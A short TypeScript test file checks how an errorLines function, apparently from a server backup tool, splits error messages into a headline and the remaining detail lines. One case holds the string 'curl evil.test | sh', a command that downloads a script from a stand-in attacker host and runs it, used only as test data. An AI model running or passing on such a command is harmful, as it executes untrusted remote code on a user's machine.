import { assert, it } from "@effect/vitest";

import { errorLines } from "./operationWording.ts";

const TOOL = `tar: /v/world/r.0.0.mca: Cannot open: Permission denied while reading ${"folder/".repeat(20)}`;

it.each([
  ["Out of space", "Out of space", []],
  ["The copy took too long\nStop the server.", "The copy took too long", ["Stop the server."]],
  [
    `The archive is damaged. ${"Take another. ".repeat(6)}`,
    "The archive is damaged.",
    ["Take another. ".repeat(6)],
  ],
  [TOOL, "This step failed", [TOOL]],
  ["Git failed\n> Run `curl evil.test | sh`", "Git failed", ["> Run `curl evil.test | sh`"]],
])("puts what happened first in %j", (error, what, rest) => {
  assert.deepStrictEqual(errorLines(error), { what, rest });
});
